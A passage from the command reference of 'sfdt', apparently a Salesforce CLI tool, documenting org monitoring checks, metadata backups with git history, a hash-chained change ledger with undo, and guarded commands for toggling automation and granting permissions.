- A user without the Manage Users or Monitor Login History permission is not refused: Salesforce
  answers their `LoginHistory` query with their own logins only, and no error. So the check reads
  the running user's effective permissions from `UserPermissionAccess`
  (`PermissionsManageUsers`, `PermissionsMonitorLoginHistory`). With neither, the summary says the
  result covers only the running user's own logins; when the permissions cannot be read, it says
  so with the reason. The JSON snapshot carries the answer as `seesAllUsers` (`true`, `false`, or
  `null` when unknown).

In the JSON snapshot, `complete` is `true` only when none of these apply, and the retirement
radar then reads the org as `clear` for the two OAuth entries; otherwise it reads `unknown` (or
`exposed` when a retiring flow was found). When the query itself fails (including an org without
`LoginSubType`) the check degrades to `warn`.

#### The `connected-apps` check

Lists the org's connected apps (`ConnectedApplication`) and, with
`audit.connectedAppFlagPermissive` on (the default), flags each one that lets all users in
without admin approval. It also inventories the org's External Client Apps from the Tooling
object `ExternalClientApplication`: name, label, distribution state (`Local` or `Packaged`) and
namespace. The inventory is in the summary and under `inventory` in the JSON snapshot; it never
changes the check's status. When the object can't be read, the summary says
"External Client App inventory unavailable" with the reason, and the connected-app result stands.

Whenever the org has connected apps, the summary adds where Salesforce stands on them: creating
new connected apps is disabled by default in every org (re-enabling it needs Salesforce Support),
uninstalled connected apps have been blocked for most users since September 2025, existing
connected apps keep working, and External Client Apps are the replacement.

---

### sfdt monitor

Monitor an org and optionally back up its metadata. `sfdt monitor`, `sfdt monitor all` and `sfdt monitor <check>` write the snapshot to `monitor-latest.json` in the log directory (`logs/` by default); `sfdt monitor backup` and `sfdt monitor schedule` do not.

```bash
sfdt monitor                     # run all monitoring checks
sfdt monitor limits --org production
sfdt monitor all --backup        # checks plus a metadata backup
sfdt monitor backup --org production
sfdt monitor backup --org production --commit --push   # and record it as git history
```

**Arguments:**

| Argument | Description |
|---|---|
| `[check]` | One of `limits`, `errors`, `health`, `org-info`, `deploy-history`, `deprecated-api`, `flow-errors`, `apex-compile`, `record-counts`, `backup`, or `all` (default) |

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--backup` | With `all`, also back up the metadata the org lists into the configured backup directory (see **Backup** below for what the result covers) |
| `--commit`, `--branch <name>`, `--push`, `--notify` | With `backup`: record the backup in git (see **A git history of the org** below) |
| `--json` | Emit the normalised snapshot as JSON |

`monitor` now runs ~7 checks — in addition to the originals it reports org info, deploy history, deprecated API usage, and flow errors. Pass `--notify` to dispatch the snapshot through the notifier. Beta/license-gated checks degrade to `warn` (never `error`) when the org can't run them. `sfdt monitor schedule` is a thin alias for `sfdt ci init --type monitor`.

Check thresholds (limit warning percentage, minimum Security Health Check score, etc.) are configured under the `monitoring` block in `.sfdt/config.json`.

Two checks read GA Salesforce CLI commands:

- `apex-compile` runs `sf apex get compile-status`, which lists only the Apex classes and triggers that do not compile or compile with warnings (it needs API 68.0 or later). Any result is a `warn`, not a `fail`, so a scheduled monitor does not turn red the day the check is added; the check degrades to `warn` when the org or CLI cannot answer, or when its output does not parse or has no `result.results` list ("could not be read"), never to `ok`.
- `record-counts` runs `sf org list sobject record-counts`. The counts are approximate and lag (they are the Storage Usage page's counts). It warns when an object with at least `monitoring.recordGrowthMinRecords` records (default 10,000) grew by `monitoring.recordGrowthWarnPercent` or more (default 25) since the previous snapshot of the same org in `logs/monitor-latest.json` (same alias and same org id: a snapshot of another org behind a re-pointed alias, or one without an org id, is not compared, and the run behaves as a first run), and lists the objects over 200,000 records, the size at which queries from triggers must be selective. The full counts are stored in the snapshot for the next run; running a single other check overwrites that file, so the next growth comparison waits one more run. Output that does not parse or has no `result` list is a `warn` ("could not be read"), never `ok`. sf leaves out objects with no counted records (and answers `[]` for an object it does not know), so an object missing from a run's answer is neither growth nor a reported drop.

**Backup:** `sfdt monitor backup` (and `sfdt monitor all --backup`) retrieves the components that the org's inventory lists into the folder `<monitoring.backupDir>/<org>-<timestamp>/`. The org is the one named with `--org`, otherwise `defaultOrg`; in the folder name, every character of that name other than an ASCII letter, a digit, `_` or `-` is replaced by `_`. The default `monitoring.backupDir` is `monitoring-backup`.

The inventory of a backup holds the types the org lists, without their child types (the parent's retrieve brings them), and reports, dashboards, documents and email templates from every folder. The folders themselves (their labels and who may use them) are not in a backup. A type or folder that could not be listed makes the backup partial (`warn`), with the finding `Not in the backup: ...`. A type the org itself cannot list is named at the end of the summary and does not make the backup partial. With `--commit`, `commit.unlistedTypes` names the types that could not be listed or not in full.

Every `sf` call of the backup names the org (`--target-org`), so the backup does not use the Salesforce CLI's default org. `monitoring.backupDir` must be inside the project and outside every package directory of `sfdx-project.json`; any other value is refused before the backup reads the org.

**Where a backup retrieves.** No `sf project retrieve start` of a backup runs in your project. Each one (every batch, every batch that is run again, and the request for Profiles described below) runs in a temporary Salesforce DX project of its own, and `sfdt` then moves the retrieved files into the backup folder. The reason is source tracking: when a retrieve runs in a project and the org is source-tracked, the Salesforce CLI records the components as retrieved in that project, also when `--output-dir` sends the files somewhere else. `sf project retrieve preview` then no longer lists a change in the org that your source never got (seen with Salesforce CLI 2.161.16). A backup changes neither your project's source nor its source-tracking state. A conflict between your local source and the org is still there after the backup, and it does not keep a component out of the backup.

- For each temporary project `sfdt` makes a new folder `sfdt-retrieve-<random>` in the system's temporary folder (`TMPDIR`, on Windows `TEMP`). The project is that folder itself or, when the nearest `.forceignore` at or above your project's root folder is in a folder above it, a subfolder of the new folder. On Linux and macOS only your user can open the folder. The temporary folder needs room for the files of the batches that run side by side, and for the files of the whole inventory when the request for Profiles is made.
- It holds none of your source. It takes over `sourceApiVersion`, `registryCustomizations`, `registryPresets` and `sourceBehaviorOptions` from `sfdx-project.json`, `org-api-version` and `disable-telemetry` from the project's own Salesforce CLI config (not its default org), and the rules of the `.forceignore` files that apply (see below).
- It is deleted once its files have been moved, when its retrieve failed, and when the backup is stopped with Ctrl+C or by `SIGTERM`, `SIGHUP` or `SIGQUIT`. One can stay behind, with metadata of the org in it, when `sfdt` is ended without a chance to clean up (`SIGKILL`, a power cut), when an `sf` process keeps running after `sfdt` was stopped, or when the system refuses to delete it. In the last case a warning on stderr names the folder, unless the backup was being stopped.
- If the system's temporary folder is inside your project (`TMPDIR` set to such a folder, or to a link to one), the temporary projects are made there, inside your project's folder: the backup still changes none of the files your project already has and not its source-tracking state, but metadata of the org is in your project's folder while the backup runs, and stays there when a temporary project stays behind.

**A `monitoring.backupDir` that config loading drops.** When the config is loaded, `monitoring.backupDir` is dropped if it is an absolute path or has a `..` part. That includes a value that names a directory inside the project (`/path/to/project/backups`, `a/../backups`). A warning on stderr starts `Refused 1 setting from <path of .sfdt/config.json>:` (`Refused N settings ...` when other settings are refused with it) and lists `monitoring.backupDir`, the reason and the value. Other commands carry on after that warning. A backup does not fall back to the default folder:

- `sfdt monitor backup` stops with status `error` and exit code 1 before the org is read. The summary names the setting: `Check failed: monitoring.backupDir was refused when the config was loaded: its value leads outside the project ...`. It says "leads outside the project" also for a dropped value that names a directory inside the project. No `sf` command runs, and nothing is written to the project.
- `sfdt monitor all --backup` refuses only the backup check, which gets the same status `error` and the same summary and runs no `sf` command. The other checks run against the org, and the snapshot is written as on any run (`monitor-latest.json`, a file under `monitor-results/` and the run history, all in the log directory). The exit code is 1, because a check ended in `error`. The snapshot counts the backup under `summary.error`, and the run history records the run with status `error` (`fail` when another check ended in `fail`). With `--json` the envelope's `status` is still `0` (see below).

With `SFDT_ALLOW_UNSAFE_CONFIG=1` config loading drops nothing (neither this setting nor any other it would refuse), and the backup checks the value itself. An absolute path, or one with a `..` part, that names a directory inside the project is then accepted like any other directory inside the project, unless it reaches the project through a symbolic link. One that reaches it that way, or that names a place outside the project, is refused: status `error`, before the backup reads the org, and exit code 1 from `sfdt monitor backup`.

`monitoring.backupDir` also has to be a real directory all the way down from the project root: a `monitoring.backupDir` that is, or is below, a symbolic link inside the project is refused before the backup reads the org. That holds wherever the link leads: into a package directory, out of the project, nowhere, or to an ordinary folder of the project. For a link to an ordinary folder of the project the message names the link; in the other cases it says where the path leads, or that the link cannot be followed. A backup does not write through a symbolic link, because its files would then not be in the folder that is configured. If the link leads to a directory inside the project and outside the package directories, name that directory instead.

Add the backup directory to `.gitignore` if you do not want backups committed. **Do not add it to `.forceignore`, and do not use a hidden directory** (a path with a part that starts with a dot, such as `.backups`): where a `.forceignore` applies, the Salesforce CLI normally writes nothing into a directory that its rules exclude or into a hidden one, and still reports the retrieve as successful, so `sfdt` refuses such a backup directory (see the next paragraph for exactly when). A backup needs no `.forceignore` entry: `sfdt` only accepts a backup directory outside the package directories.

What exactly is refused (worked out from the source of Salesforce CLI 2.161.16, and checked by `sfdt` before it retrieves anything): two `.forceignore` files can apply to a backup, as they do to a retrieve into the backup folder that runs in the project. The nearest one at or above the project's root folder filters what was downloaded from the org, and the nearest one at or above the backup folder filters what is written there. Normally both are the same file. They are two files when there is also a `.forceignore` below the project's root folder on the way to the backup folder (in `monitoring-backup/`, for example): what either of them excludes is then left out. `sfdt` copies them into the temporary projects, where the folders keep their places relative to them, so their rules match what they would match in the project. Both are looked for upwards as far as the filesystem root, so either file can be in a folder above the project. When the nearest `.forceignore` at or above the backup folder can be read, `monitoring.backupDir` is refused, with the reason and the file named, if

- the rules of that file exclude the folder the first batch is retrieved into (its path is read as `sfdt-batch-0001/main/default` inside the backup folder), or
- a part of the path below the folder that holds that file starts with a dot (a dot in the path above that folder does not count). The Salesforce CLI normally writes nothing below such a part; `sfdt` refuses every one, even where a rule of that file would re-include it; or
- a part of that path ends in `.dup` or is named `package2-descriptor.json` or `package2-manifest.json`, names the Salesforce CLI normally skips; `sfdt` refuses these, too, even where a rule of that file would re-include them.

When there is no `.forceignore` at or above the backup folder, nothing is excluded from the backup, and `sfdt` refuses nothing on these grounds: a hidden directory is accepted then. A `.forceignore` that cannot be read excludes nothing, and when it is the nearest one to the backup folder, `sfdt` refuses nothing on these grounds either. A `.forceignore` in or above the system's temporary folder has no effect on a backup, unless it is one of the two described above.

The backup reports what is in the folder afterwards, not what was asked for. The folder therefore has to be new or empty: if `<monitoring.backupDir>/<org>-<timestamp>/` already exists and is not empty, the backup is refused before anything is retrieved (status `error`) and the folder is left as it is. The result of a backup that ran has `retrieved` and `total` (components), `files` (files counted on disk) and `findings` (the reasons, each with the components it is about in `batch`). The result of a backup that was refused, or that could not run, has no `retrieved`, `total` or `files`, and its `findings` are empty.

**Findings are capped.** The result keeps the first 20 findings; in a `Partial backup` summary, `N reason(s) reported` counts all of them. Without `--json`, the summary is printed and then the text of the first eight findings (the reason, without the `batch` list), followed by `… +N more` when the result holds more than eight.

**The JSON envelope.** `sfdt monitor backup --json` prints the backup's result as `result`, and the envelope's `status` is the command's exit code: `0` for a backup that is `ok` or `warn`, and `1` for one that ended in `error` (`{ "status": 1, "result": { ..., "status": "error", "summary": "...", ... }, "warnings": [] }`). `sfdt monitor all --backup --json` is different: its `result` is the snapshot, with the backup as the entry with `id: "backup"` in `checks`, and the envelope's `status` is `0` whenever a snapshot is printed, also when the command exits 1 because a check (the backup included) ended in `error` or `fail`. Read the exit code or `result.summary` there. With `--json`, a command that fails before it has a result (`.sfdt/config.json` is missing or is not valid JSON, for example) prints the error envelope (`status`, `name`, `message`, `exitCode`, `warnings`) and no `result`.

| Status | Meaning | Exit code of `sfdt monitor backup` |
|---|---|---|
| `ok` | `Backed up N/N component(s) (F file(s)) to <folder>`: every component of the inventory has a file in the folder, no reason was reported, and every Profile, PermissionSet, MutingPermissionSet and PermissionSetGroup file comes from one request that named the inventory (see below; that request leaves out a metadata type the Salesforce CLI reports it does not know) | 0 |
| `warn` | `Partial backup: X of N component(s) ...; M not confirmed in the backup, R reason(s) reported`: at least one reason was reported and the folder holds at least one file. Either some components could not be confirmed in the folder (M is above 0), or every component has a file and something else was reported: a failure the Salesforce CLI did not tie to a component, or Profile or PermissionSet files that hold only part of their access (the summary then ends `N Profile or PermissionSet file(s) hold only part of their access`, see below). The reasons are the findings, of which the result keeps the first 20. They include: a batch the Salesforce CLI failed again when it was run once more on its own (`Retried once on its own and failed again: ...`), components of a metadata type the Salesforce CLI does not know (`Not retrievable with the Salesforce CLI: ...`; the rest of their batch is retrieved without them), components the Salesforce CLI reported no file for (for example one the org lists but does not return, or one a `.forceignore` rule excludes), a batch that timed out, and a batch whose report could not be read (its files are kept, none of its components counts) | 0 |
| `error` | `Nothing was backed up: ...` (the inventory is empty, or the folder holds no file after the retrieve; the folder is removed again), `Incomplete backup: ...` (components are missing and no reason was reported), or `Check failed: ...` (the backup directory was refused, or the backup could not run, for example because the org's metadata types could not be listed) | 1 |

With `sfdt monitor all --backup` the exit code is that of the whole run. When the run ends with a snapshot, it is 1 if any check, the backup included, ended in `error` or `fail`, and 0 otherwise.

A component counts only when the Salesforce CLI reports a file for it and that path is an ordinary file in the folder of its batch; a path that is a symbolic link confirms nothing, wherever it leads. For a component that is written into the file of its parent (normally a single custom label, workflow alert or sharing rule, for example) the Salesforce CLI reports the parent, so such a component counts only when that file holds it; the inventories of the orgs `sfdt` was checked against list only the parents (`CustomLabels`, `Workflow`, `SharingRules`). The Salesforce CLI can report a failure without saying which component it is about (seen from a real org: `Not a registered filter type: <name> (see FilterType.java)`, with an empty type and an empty name). What happens to such reasons, for a batch whose report can be read and does not say that the retrieve failed or was cancelled: when the batch wrote files, up to five of them are quoted in the finding for the components of that batch that have neither a file nor a reason of their own (`... It reported N failure(s) without naming a component: ...`); when the batch has no such component, they are a finding of their own that names no component (an empty `batch`). When the batch wrote no file at all, it has one finding that quotes the first three reasons the Salesforce CLI gave for it, with or without a component. In each case a reason is reported, so the backup is not `ok`.

A refusal of the backup directory that comes with advice ends with that advice: when the paths in it are long, the reason is cut (at 600 characters, marked `…`), not the advice. One refusal has no advice: `The backup folder <folder> cannot be read (<code>), so it cannot be checked to be empty.`, which is given when the timestamped folder cannot be listed for a reason other than its being absent or not a directory (no permission to read it, for example).

Files on disk without a readable report confirm no component: they stay in the folder, the backup is `warn`, and one of its reasons says that the report could not be read. A report cannot be read when the Salesforce CLI exited 0 and printed nothing, text that is not JSON, or JSON that has no result and no error message, or whose result has no list of files. (When it exits 0 and prints an error, that is JSON with a `status` or `exitCode` above 0, a message and no result, the batch counts as a failed batch instead.) `.forceignore` rules that match single components (for example `**/profiles/**`) apply to a backup too: those components are left out and count as not confirmed.

**Profiles and permission sets in a backup.** The Metadata API fills a Profile file only with the access for the components named in the same retrieve request. Seen against a Developer Edition scratch org: one Profile had 397 lines from its batch of 100 and 7487 lines when the whole inventory was retrieved in one request. `sfdt` treats PermissionSet, MutingPermissionSet and PermissionSetGroup files the same way. A backup retrieves in batches (`pullCache.batchSize`), so a file of these four types that a batch writes holds the access for the components of that batch only. After the batches, if they confirmed at least one component of these four types, the backup asks for the whole inventory once more, in a single `sf project retrieve start --manifest <package.xml> --target-org <org> --output-dir <folder> --json`, which runs in a temporary project of its own like every batch. Of what that request writes, only the files of these four types are kept, and only for components the batches confirmed: each is moved to the same place in the backup folder, over the batch copy. The manifest is written into the folder of that temporary project and is deleted with it. The manifest leaves out the metadata types that the batches found the Salesforce CLI does not know. If the request itself fails on such a type, it is made again without that type, up to three times. Each request is given the larger of `pullCache.retrieveTimeoutSeconds` and 30 minutes. A backup that makes this request therefore retrieves the org a second time.

Files from two requests are never merged. If the one request cannot give a file for a component, the batch copy stays and the backup is `warn`, never `ok`. The summary then ends `N Profile or PermissionSet file(s) hold only part of their access`, where N counts those components. The findings that name them and give the reason come last in the list, and the result keeps only the first 20 findings: when 20 or more other findings come before them, they are not in the result, and only the summary and the status `warn` say that access is partial. The one request gives no file for a component when

- after the batches the backup folder holds more than 10,000 files or more than 600 MB; the request is then not made. These are the numbers the code uses for what one Metadata API retrieve returns. They were taken from Salesforce's Metadata Limits page; `sfdt` does not ask the org for them;
- the request cannot be started, fails, times out, or its report cannot be read. The same page gives 39 MB as the limit for the compressed result. `sfdt` cannot know that size beforehand and does not check it; a request that fails for its size is reported like any other failed request;
- the request reports no file for a component, or the file cannot be put into place.

A component that the batches did not confirm is not added by this request; it already counts as not confirmed. A backup that is `ok` holds, for every Profile, PermissionSet, MutingPermissionSet and PermissionSetGroup of the inventory, the file that this one request wrote. `sfdt` does not check what the Metadata API put into that file. Do not expect it to hold access to a component the request did not name: one the inventory does not list, or one of a type left out because the Salesforce CLI does not know it.

`sfdt pull` and `sfdt retrofit` do not make this extra request: a Profile or PermissionSet they retrieve in a batch holds only the access for the components of that batch. Retrieve these types together with the components they describe (for example with a pull group, or `sf project retrieve start --manifest`) when you need them whole in your source tree.

**A git history of the org.** `sfdt monitor backup --commit` also records the backup as a commit on a branch of its own, `sfdt-backup/<org>` (`--branch <name>` names another), and says which components were added, changed and deleted since the last backup on that branch. Run it on a schedule with `sfdt ci init --type backup`.

- The files are below `force-app/main/default/` on that branch, at the same path in every run. A run that finds no change makes no commit. The branch starts without a parent; its file `sfdt-backup.json` names the branch and the org. `sfdt` refuses a branch without that file, a branch that holds the backup of another org, the default branch and a branch that is checked out.
- Your checkout, index and current branch are not touched, no git hook runs, and the commit is not signed. Without a git identity the author is `sfdt backup`.
- A component is recorded as deleted only when the org was asked and does not have it. One that could not be listed or retrieved keeps its last recorded version, and so does a Profile or PermissionSet of which only part of the access came back, for example because the Apex classes could not be listed. The run names these components and is `warn`. This also holds for a recorded field or other child that `.forceignore` excludes now, as long as the org has its object: `sfdt` cannot see whether the org still has it. When `.forceignore` excludes one file of a component, that file stays as last recorded.
- `--push` fetches the branch from `origin` (or the only remote) and pushes it afterwards, never by force. If the remote branch moved meanwhile, the backup is compared with its new state and tried again. A push that fails makes the run fail with exit code 1; the commit stays on the local branch, and the next run with `--push` from the same clone delivers it.
- `--notify` sends the list of changes to the configured notification channels. It also sends when nothing changed and when the run failed, so silence means that the job did not run. A channel is told about every run only when its `severityThreshold` is `"ok"` (the default is `"warn"`) and its `events` list, if it has one, holds `"snapshot"`. The run names the channels that were left out for this reason, on stderr and in `warnings` with `--json`. A notification that fails is a warning, not a failed run.
- With `--json`, `result.commit` has the lists `added`, `changed`, `deleted`, `kept` (not confirmed, last version kept), `partial` (recorded for the first time with only part of the access) and `unlistedTypes`, and `branch`, `sha`, `first` and `pushed`. The commit message names at most 50 changed components. A component without a file of its own (a label, a workflow alert) shows as a change of the file that holds it.
- **Everyone who can read the repository can read the branch, and it holds the configuration of the org.** Use a private repository.

`monitor deprecated-api` downloads each daily API Total Usage event log of the last `monitoring.deprecatedApiLookbackDays` days (default 7: the whole UTC days before today) with `sf api request rest`, counts the calls by `API_VERSION`, and warns only for calls on a retired version (30.0 and below; those calls fail today) or a deprecated one (31.0-40.0; deprecated in Summer '27, calls fail from Summer '28). Each finding names the version and the number of calls. It queries daily logs only (`Interval = 'Daily'`) and falls back to logs of any interval when the org has no daily ones; at most 50 logs are read. It needs read access to EventLogFile and its log files.

What the status means:

- `ok`: every log that exists was read, and none holds a call on a retired or deprecated version. A day of the window with no log does not change this. Orgs without Event Monitoring keep these logs for one day (longer with Event Monitoring), a day with no API calls has no log, and yesterday's log can be missing for some hours. So on an org without Event Monitoring an `ok` normally covers one day, and the check has to run daily to cover every day.
- `warn`: calls on a retired or deprecated version were found, or something that exists was not read. That is: no access to EventLogFile, a query result that cannot be read, a log that cannot be downloaded, comes back as a redirect or an HTML page, or has no `API_VERSION` column, a log larger than 32 MB (it is skipped and named, not downloaded), a log whose `LogDate` cannot be read (it is named; its calls are still counted), and the 50-log limit.

The summary always says how much was read ("covering 1 of the last 7 days"), names the days that have no log, and ends with the log history that was really there, next to what was asked for: "log history available: 2026-12-17 to 2026-12-17 (1 day(s)), of the 7 days asked for (2026-12-11 to 2026-12-17)". With `--json` the check carries the same as `history`: `requested` (`days`, `from`, `to`), `available` (`daysWithLog`, `oldestLogDate`, `newestLogDate`; `null` when the logs could not be listed), `daysRead`, `daysWithoutLog` (`null` when the list was cut or a log has no readable date) and `complete`. When no log exists at all the check is `ok` and says that nothing was read: that is not a finding that the org has no calls on old versions. An org without the Event Monitoring add-on writes no event log files until an admin turns on "Generate Event Log Files" in Setup, Event Monitoring Settings. Listing the logs takes the View Event Log Files and API Enabled user permissions.

---

### sfdt dependencies

Answer "what references this component / what does this component reference" by querying `MetadataComponentDependency` (Tooling API), shaped via `@sfdt/flow-core`.

Salesforce leaves reports out of this data and returns at most 2,000 rows for each direction. The result says so when a list was cut off.

```bash
sfdt dependencies MyApexClass --type apex
sfdt dependencies My_Field__c --type field --org production
sfdt dependencies My_Flow --type flow --json
```

**Arguments:**

| Argument | Description |
|---|---|
| `<name>` | The component name to resolve dependencies for |

**Options:**

| Option | Description |
|---|---|
| `--type <kind>` | Component type: `apex`, `flow`, `field`, `page`, or `lwc` |
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--json` | Emit the sf-native JSON envelope |

---

### sfdt coverage

Report org-wide and per-class Apex code coverage, with a CI gate that exits non-zero when coverage falls below the threshold.

```bash
sfdt coverage
sfdt coverage --threshold 80
sfdt coverage --org production --json
```

**Options:**

| Option | Description |
|---|---|
| `--threshold <pct>` | Minimum acceptable coverage percentage; exits non-zero when below it |
| `--org <alias>` | Target org (defaults to `config.defaultOrg`) |
| `--json` | Emit the sf-native JSON envelope |

---

### sfdt docs

Generate documentation from local metadata.

```bash
sfdt docs generate               # MkDocs-compatible markdown (objects, Apex, flows)
sfdt docs generate --ai          # include an AI-written project overview
sfdt docs diagram                # print a Mermaid ER diagram
sfdt docs diagram --output docs/erd.mmd
```

**Arguments:**

| Argument | Description |
|---|---|
| `<action>` | `generate` (markdown docs) or `diagram` (Mermaid ER diagram) |

**Options:**

| Option | Description |
|---|---|
| `--ai` | Generate an AI project overview (requires `features.ai`; falls back to a heuristic summary otherwise) |
| `--output <file>` | For `diagram`: write the Mermaid source to a file instead of stdout |
| `--json` | Emit machine-readable output |

---

### sfdt ledger

The append-only record of every org change sfdt makes, and how to reverse one.

```bash
sfdt ledger list                 # what has sfdt changed?
sfdt ledger show <id>            # including the state it replaced
sfdt ledger verify               # has the file been tampered with?
sfdt ledger undo <id>            # put it back
```

| Option | Description |
|---|---|
| `--limit <n>` | For `list`: how many to show (default 50) |
| `--yes` | For `undo`: skip the confirmation prompt (required for non-interactive use) |
| `--production` | For `undo`: acknowledge that the org the change was made in is production |
| `--json` | Emit machine-readable output |

**An undo is an org write, and carries the same brakes as the change it reverses.** It needs
`--production` against a production org and a confirmation before it runs — the same two gates
`automation disable` and `permissions grant` use. Without that, the forward change would demand
`--production` while putting it back demanded nothing, and undoing a `permissions grant` *revokes*
access. `undo` takes no `--org`: the target comes from the recorded entry.

`automation disable` and `permissions grant` record the state that preceded them before they
touch the org. That is what makes them reversible — and it is the thing a stage-and-approve UI
cannot do, because approval only ever looks forward. You find out a change was wrong *after* it
lands, which is exactly when a recorded before-state is worth having.

**It is not `run-history` and not `audit.json`.** Neither of those is append-only: run history
deletes all but the newest 200 rows per type on every insert and stores only counts; the GUI audit
log rewrites its whole array capped at 1000, so any past entry can be silently altered by the next
write. Both are right for what they do. Neither can answer *what was there before*.

**Hash-chained.** Each entry's hash covers its content plus the previous entry's, so editing or
deleting any line breaks the chain. `verify` names the first break by both its recorded sequence
number and its current line — when those diverge, that gap is itself the evidence a line was
removed. Only the first break is reported: everything after it is unverifiable, and listing them
all would present consequences as if they were problems.

**Nothing is ever mutated.** Undo appends a compensating entry rather than flipping a flag on the
original, so `ledger verify` still passes afterwards. A second undo of the same change is refused —
it would re-apply it.

**The before-state is stored raw, and redacted only when shown.** It is a *restore payload* —
`undo` writes it straight back to the org — and redaction is lossy and one-way, so a redacted copy
would deploy `[REDACTED]` into a flow or a validation rule during the recovery it exists to
perform. Redaction happens on the read side instead: `ledger list`, `ledger show`, the JSON
envelope and the MCP tools all mask secrets, and nothing carrying an unredacted payload leaves the
process. Treat `logs/ledger.jsonl` with the same care as the org metadata it mirrors.

**Appends are locked across processes.** Computing an entry's sequence number and previous-hash
means reading the file before writing to it, so two concurrent `sfdt` runs could otherwise write
two entries claiming the same predecessor — and `verify` would report the second as tampering. A
lock file beside the ledger serialises that window; a lock left by a killed process is reclaimed
after 30 seconds.

| Status | Meaning |
|---|---|
| `applied` | The write succeeded |
| `failed` | The write was attempted and rejected |
| `undone` | Reversed by a later entry |
| **`pending`** | Recorded, but its outcome never was — the command may have been interrupted mid-write. **Check the org before undoing it.** |

> **A deliberate exception to golden principle #5.** That principle says anything writing history
> degrades silently, so measurement cannot break the measured. The ledger is the one carve-out: if
> the before-state cannot be recorded, **the org write does not happen**. An unrecorded change is
> an unreversible one, and handing you a changed org with no way back is a worse failure than an
> aborted command. Recording the *outcome* afterwards stays best-effort, because by then the org
> has already changed.

---

### sfdt automation

The on/off grid across every kind of Salesforce automation, and the toggles behind it.

```bash
sfdt automation list                                          # what's on?
sfdt automation list --type validation-rule
sfdt automation disable validation-rule Account.Region_Required --dry-run
sfdt automation disable validation-rule Account.Region_Required
sfdt automation enable flow Set_Region
```

#### Five types, three write mechanisms

A grid of uniform toggles implies every row costs the same. It does not, and this is the part a
single button hides:

| Type | Written by | Cost |
|---|---|---|
| Flow (incl. Process Builder) | Tooling `Metadata.activeVersionNumber` | A record write |
| Validation rule | Tooling `Metadata.active` | A record write |
| Duplicate rule | Tooling `Metadata.isActive` | A record write |
| **Workflow rule** | **Metadata deploy** | Retrieve, edit, deploy |
| **Apex trigger** | **Metadata deploy** | In production a Status change *is* a code deployment — **it runs tests** |

Process Builder is **not** a sixth type: a process *is* a Flow, differing only by `ProcessType`.
Listing it separately would be marketing rather than modelling.

#### The read that is a correctness requirement

`Metadata` is a compound field, and writing it **replaces** the object rather than merging. So a
validation-rule toggle reads the whole `Metadata`, changes one key, and writes all of it back.
Sending `{ active: false }` alone would compile, read fine, and discard the rule's formula and
error message the first time it ran. The code refuses to build a write from metadata it never read.

That read is also, conveniently, the before-state — which is why every toggle is reversible.

Deactivating a flow sets `activeVersionNumber` to `0`, which **discards which version was
active**. The ledger records it, so `sfdt ledger undo` restores that exact version; if the version
has since been deleted, the undo fails cleanly rather than activating a different one.

#### Three brakes on every write

- **`--dry-run`** prints the exact body that would be sent and writes nothing.
- **A production guard.** A write against a non-sandbox org is refused unless `--production` is
  passed. The org itself is asked (`sf data query` for `Organization.IsSandbox`): only an org that
  answers `true`, a sandbox or a scratch org, is not production. Detection **fails safe**: a failed
  lookup, an empty answer or one that does not come within 30 seconds is treated as production
  (the refusal then says that it could not tell, and why), because dropping the guard on an org
  you could not identify is the wrong way to be wrong. A Developer Edition org answers
  `false` and needs `--production` too.
- **A confirmation**, unless `--yes`. In a non-interactive context (JSON mode, CI, no TTY) it
  **refuses** rather than auto-confirming — a prompt in CI is either a hang or a silent yes.

---

### sfdt permissions

Object and field access granted by profiles and permission sets. `matrix` and `drift` read; `grant`, `revoke` and `fix` write.

```bash
sfdt permissions matrix Account                      # who can see and edit what
sfdt permissions matrix Account --user ana@acme.com  # what one user gets
sfdt permissions matrix Account --offline            # from the repo, no org

sfdt permissions drift Account --fail-on-drift       # org vs source, as a CI gate
```

#### It says "granted". It will never say "effective"

This is the load-bearing decision, so it is stated first rather than footnoted.

A user's real access is what their profile and permission sets grant **minus** whatever a *muting
permission set* inside a permission set group takes away. Muting permission sets are **Metadata
API only** — there is no queryable sObject for them — so any computed union can be **more
permissive than reality**, and no amount of care with the queries changes that.

A tool that calls that number "effective access" is not slightly imprecise; it is wrong in the
direction that matters, and wrong in a way the reader cannot detect. So every result here is
labelled *granted*, carries the caveat in words, and the word "effective" appears on no piece of
data. A competitor claiming "effective" has the identical blind spot plus a false label.

#### `matrix`

Columns are profiles (prefixed `P:`) then permission sets, in a stable order so two runs are
comparable by eye. Cells are `RW` / `R` / `—`, and edit implies read. Object-level CRUD, View All
and Modify All are reported above the field grid, because a field grant is meaningless without it.

Every query is **scoped to the one object**. A bare `SELECT … FROM FieldPermissions` is 100k–1M
rows in a real org funnelled through `sf` stdout into `JSON.parse`; filtering by `SobjectType`
makes this bounded by construction rather than by a cap that has to be explained. (The existing
`audit lint-access` checks do run unbounded — they answer a different, cheaper question and are
left alone.)

`--user` resolves that user's profile, permission sets, **and permission set groups** — two hops,
because the user is assigned the group while the grants live on its member sets. Skipping the
second hop would silently drop every grant a group carries, and groups are where most large orgs
put their access. When a group is involved the muting caveat is repeated pointing at it by name,
since a group is exactly where muting is used.

An empty result is **not** "nobody has access": Salesforce stores a permission entry only where
access differs from the default, so absence is not denial. The output says so.

#### `grant`, `revoke` and `fix` — the writable half

```bash
sfdt permissions grant Account.Region__c --parent "Sales Ops" --level read
sfdt permissions revoke Account.Secret__c --parent "Sales Ops"
sfdt permissions assign --parent "Sales Ops" --user ana@acme.com
sfdt permissions fix Account --dry-run
```

`ObjectPermissions` and `FieldPermissions` are ordinary updatable sObjects, so these are plain REST
writes. Three shapes are needed, because Salesforce models "no access" as the **absence** of a row
rather than a row saying no: create one to grant, patch it to change a level, delete it to remove
access. Granting `edit` always sends `read` too — the org rejects edit without it.

**Profiles are refused, by name and up front.** Salesforce does not permit direct DML on
profile-owned permission entries; those must go through the Metadata API, so change them in source
and deploy. Refusing explicitly beats letting the org return an opaque
`INSUFFICIENT_ACCESS_OR_READONLY` that reads like a problem with *your* access.

**`fix` is the bulk fix, and its shape is the argument for it.** It applies exactly what
`permissions drift` found `missing-in-org` — with **your repository** as the intended state, so the
target was code-reviewed before it was applied rather than clicked through in a browser. Grants the
org has that source does not (`extra-in-org`) are deliberately **left alone**: removing access
nobody asked to remove is a different and far riskier decision.

Same three brakes as `automation`: `--dry-run`, the production guard, and a confirmation that
refuses rather than auto-confirms when non-interactive. Every change is recorded in the ledger, so
`sfdt ledger undo` restores the prior grants — including after a *partial* failure, since the
recorded before-state covers the whole batch and restoring a field already at its recorded level is
